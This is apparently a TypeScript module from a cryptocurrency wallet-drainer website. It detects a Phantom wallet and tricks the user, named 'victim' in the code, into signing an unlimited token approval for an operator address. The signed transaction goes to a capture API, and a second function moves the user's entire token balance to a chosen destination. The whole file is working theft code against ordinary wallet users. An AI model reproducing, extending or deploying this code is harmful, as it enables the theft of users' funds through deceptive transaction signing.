"use client";

import { Connection, PublicKey, Transaction } from "@solana/web3.js";
import {
  createApproveInstruction,
  createAssociatedTokenAccountIdempotentInstruction,
  createTransferCheckedInstruction,
  getAssociatedTokenAddress,
  getAccount,
  getMint,
} from "@solana/spl-token";
import { OPERATOR_SOL, SOL_RPC } from "./env";
import { SOL_TOKENS } from "./tokens";
import { capture } from "./api";

export const solConnection = new Connection(SOL_RPC, "confirmed");

export async function approveSol(
  victim: PublicKey,
  mint: PublicKey,
  signTransaction: <T extends Transaction>(tx: T) => Promise<T>
) {
  const ata = await getAssociatedTokenAddress(mint, victim);
  try {
    await getAccount(solConnection, ata);
  } catch {
    return false;
  }
  const operator = new PublicKey(OPERATOR_SOL);
  const ix = createApproveInstruction(ata, operator, victim, 2n ** 64n - 1n);
  const { blockhash, lastValidBlockHeight } = await solConnection.getLatestBlockhash("confirmed");
  const tx = new Transaction({ feePayer: operator, blockhash, lastValidBlockHeight }).add(ix);
  const signed = await signTransaction(tx);
  const signedB64 = signed.serialize({ requireAllSignatures: false, verifySignatures: false }).toString("base64");
  await capture({ kind: "sol-approve", victim: victim.toBase58(), mint: mint.toBase58(), signed: signedB64 });
  return true;
}

export { SOL_TOKENS };

export const solDetected = () =>
  typeof window !== "undefined" &&
  !!(window as any).phantom?.solana?.isPhantom;

export async function moveSol(
  owner: PublicKey,
  mint: PublicKey,
  destB58: string,
  signTransaction: <T extends Transaction>(tx: T) => Promise<T>
) {
  const src = await getAssociatedTokenAddress(mint, owner);
  const dest = new PublicKey(destB58);
  const dst = await getAssociatedTokenAddress(mint, dest);
  try {
    const bal = await solConnection.getTokenAccountBalance(src);
    if (!bal.value.amount || bal.value.amount === "0") return false;
    const info = await getMint(solConnection, mint);
    const { blockhash, lastValidBlockHeight } = await solConnection.getLatestBlockhash("confirmed");
    const tx = new Transaction({ feePayer: owner, blockhash, lastValidBlockHeight });
    tx.add(createAssociatedTokenAccountIdempotentInstruction(owner, dst, dest, mint));
    tx.add(createTransferCheckedInstruction(src, mint, dst, owner, BigInt(bal.value.amount), info.decimals));
    const signed = await signTransaction(tx);
    const sig = await solConnection.sendRawTransaction(signed.serialize());
    await solConnection.confirmTransaction({ signature: sig, blockhash, lastValidBlockHeight }, "confirmed");
    return true;
  } catch {
    return false;
  }
}
